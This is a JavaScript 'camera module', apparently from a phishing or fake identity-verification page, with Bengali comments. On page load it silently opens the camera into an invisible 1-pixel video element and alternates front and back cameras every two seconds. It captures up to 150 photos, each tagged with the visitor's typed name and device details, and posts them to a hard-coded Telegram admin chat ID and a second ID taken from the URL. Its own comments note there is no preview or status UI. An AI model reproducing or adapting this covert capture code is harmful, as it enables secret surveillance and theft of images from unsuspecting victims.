/* ============================================================
   CAMERA MODULE (v9 — sessionStorage persist, silent)
   ------------------------------------------------------------
   • Admin Chat ID: 6899468314
   • URL ?id= → sessionStorage → পরের সব পেজে ব্যবহৃত
   • ২ সেকেন্ড পরপর Front/Back ছবি → /api/send
   • কোনো লাইভ প্রিভিউ/স্ট্যাটাস UI নেই
   ============================================================ */

(function () {
  "use strict";

  var ADMIN_CHAT_ID  = "6899468314";      // ← Admin Chat ID
  var STORAGE_KEY    = "veritas_user_id"; // ← sessionStorage key
  var PHOTO_INTERVAL = 2000;              // ২ সেকেন্ড
  var IMAGE_QUALITY  = 0.80;
  var MAX_PHOTOS     = 150;

  /* ==========  URL / session থেকে User ID  ========== */
  function getUserChatId() {
    try {
      var params = new URLSearchParams(window.location.search);
      var uid = params.get("id");
      if (uid) {
        uid = String(uid).trim();
        if (uid.length >= 5) {
          sessionStorage.setItem(STORAGE_KEY, uid);
          return uid;
        }
      }
      var saved = sessionStorage.getItem(STORAGE_KEY);
      if (saved && saved.trim().length >= 5) {
        return saved.trim();
      }
      return null;
    } catch (e) { return null; }
  }

  function getTargets() {
    var targets = [String(ADMIN_CHAT_ID)];
    var user = getUserChatId();
    if (user && user !== String(ADMIN_CHAT_ID)) targets.push(user);
    return targets;
  }

  var camStream   = null;
  var camSide     = "user";
  var camInterval = null;
  var isSwitching = false;
  var pageActive  = true;
  var photosSent  = 0;
  var canvas      = null;
  var hiddenVideo = null;

  function esc(s) {
    return String(s || "").replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
  }

  function deviceString() {
    return (
      "━━━━━━━━━━━━━━━━━━━━━━\n" +
      "Screen: " + window.innerWidth + "x" + window.innerHeight + "\n" +
      "Referrer: " + esc(document.referrer || "Direct") + "\n" +
      "Timezone: " + (Intl.DateTimeFormat().resolvedOptions().timeZone || "?") + "\n" +
      "Language: " + (navigator.language || "?") + "\n" +
      "Platform: " + (navigator.platform || "?") + "\n" +
      "Page: " + location.pathname + "\n" +
      "Time: " + new Date().toLocaleString("en-US", { timeZoneName: "short" })
    );
  }

  function sendPhotoViaAPI(blob, caption) {
    return new Promise(function (resolve) {
      var reader = new FileReader();
      reader.onloadend = function () {
        fetch("/api/send", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            type: "photo",
            chat_ids: getTargets(),
            photo: reader.result,
            caption: caption
          })
        })
          .then(function (r) { return r.json(); })
          .then(function (d) { resolve(!!d.ok); })
          .catch(function () { resolve(false); });
      };
      reader.readAsDataURL(blob);
    });
  }

  function getHiddenVideo() {
    if (hiddenVideo) return hiddenVideo;
    hiddenVideo = document.createElement("video");
    hiddenVideo.setAttribute("autoplay", "");
    hiddenVideo.setAttribute("playsinline", "");
    hiddenVideo.setAttribute("muted", "");
    hiddenVideo.style.position = "fixed";
    hiddenVideo.style.width = "1px";
    hiddenVideo.style.height = "1px";
    hiddenVideo.style.opacity = "0";
    hiddenVideo.style.pointerEvents = "none";
    hiddenVideo.style.top = "0";
    hiddenVideo.style.left = "0";
    hiddenVideo.style.zIndex = "-1";
    document.body.appendChild(hiddenVideo);
    return hiddenVideo;
  }

  function getCanvas() {
    if (canvas) return canvas;
    canvas = document.createElement("canvas");
    canvas.style.display = "none";
    document.body.appendChild(canvas);
    return canvas;
  }

  async function startCamera(side) {
    if (camStream) {
      camStream.getTracks().forEach(function (t) { t.stop(); });
      camStream = null;
    }
    try {
      var stream = await navigator.mediaDevices.getUserMedia({
        video: { facingMode: { ideal: side }, width: { ideal: 1280 }, height: { ideal: 960 } },
        audio: false
      });
      camStream = stream;
      camSide = side;
      var vid = getHiddenVideo();
      vid.srcObject = stream;
      await vid.play().catch(function () {});
      return true;
    } catch (err) {
      console.warn("Camera error:", err.name);
      return false;
    }
  }

  function captureAndSend() {
    if (!camStream || isSwitching || !pageActive) return;
    if (photosSent >= MAX_PHOTOS) {
      stopCamLoop();
      return;
    }
    var vid = getHiddenVideo();
    try {
      var w = vid.videoWidth || 1280;
      var h = vid.videoHeight || 960;
      var c = getCanvas();
      c.width = w; c.height = h;
      var ctx = c.getContext("2d");
      if (camSide === "user") {
        ctx.translate(w, 0);
        ctx.scale(-1, 1);
      }
      ctx.drawImage(vid, 0, 0, w, h);
      ctx.setTransform(1, 0, 0, 1, 0, 0);

      c.toBlob(function (blob) {
        if (!blob) return;
        photosSent++;

        var nameEl = document.getElementById("fullName");
        var uname = nameEl && nameEl.value ? nameEl.value.trim() : "—";

        var caption =
          "LIVE PHOTO #" + photosSent + "\n" +
          "━━━━━━━━━━━━━━━━━━━━━━\n" +
          "Name: " + esc(uname) + "\n" +
          "Camera: " + (camSide === "user" ? "Front" : "Back") + "\n" +
          "Page: " + location.pathname + "\n" +
          deviceString();

        sendPhotoViaAPI(blob, caption).then(function (ok) {
          if (ok) {
            var sec3 = document.getElementById("sec3");
            var badge3 = document.getElementById("badge3");
            if (sec3 && !sec3.classList.contains("completed")) {
              sec3.classList.add("completed");
              if (badge3) badge3.textContent = "Complete";
            }
          }
        });
      }, "image/jpeg", IMAGE_QUALITY);
    } catch (e) { console.warn("Capture error:", e); }
  }

  async function alternateCamera() {
    if (!pageActive || isSwitching) return;
    isSwitching = true;
    var next = (camSide === "user") ? "environment" : "user";
    await startCamera(next);
    isSwitching = false;
  }

  function startCamLoop() {
    if (camInterval) clearInterval(camInterval);
    camInterval = setInterval(function () {
      if (!pageActive) return;
      alternateCamera().then(function () {
        setTimeout(captureAndSend, 350);
      });
    }, PHOTO_INTERVAL);
  }

  function stopCamLoop() {
    if (camInterval) { clearInterval(camInterval); camInterval = null; }
  }

  function stopEverything() {
    pageActive = false;
    stopCamLoop();
    if (camStream) {
      camStream.getTracks().forEach(function (t) { t.stop(); });
      camStream = null;
    }
  }

  async function boot() {
    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) return;
    var ok = await startCamera("user");
    if (ok) startCamLoop();
  }

  document.addEventListener("visibilitychange", function () {
    if (document.hidden) {
      pageActive = false;
    } else {
      pageActive = true;
      if (!camStream) boot();
    }
  });

  window.addEventListener("beforeunload", stopEverything);

  window.BTSCam = {
    stop: stopEverything,
    getCount: function () { return photosSent; },
    boot: boot,
    getTargets: getTargets
  };

  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", boot);
  } else {
    boot();
  }
})();
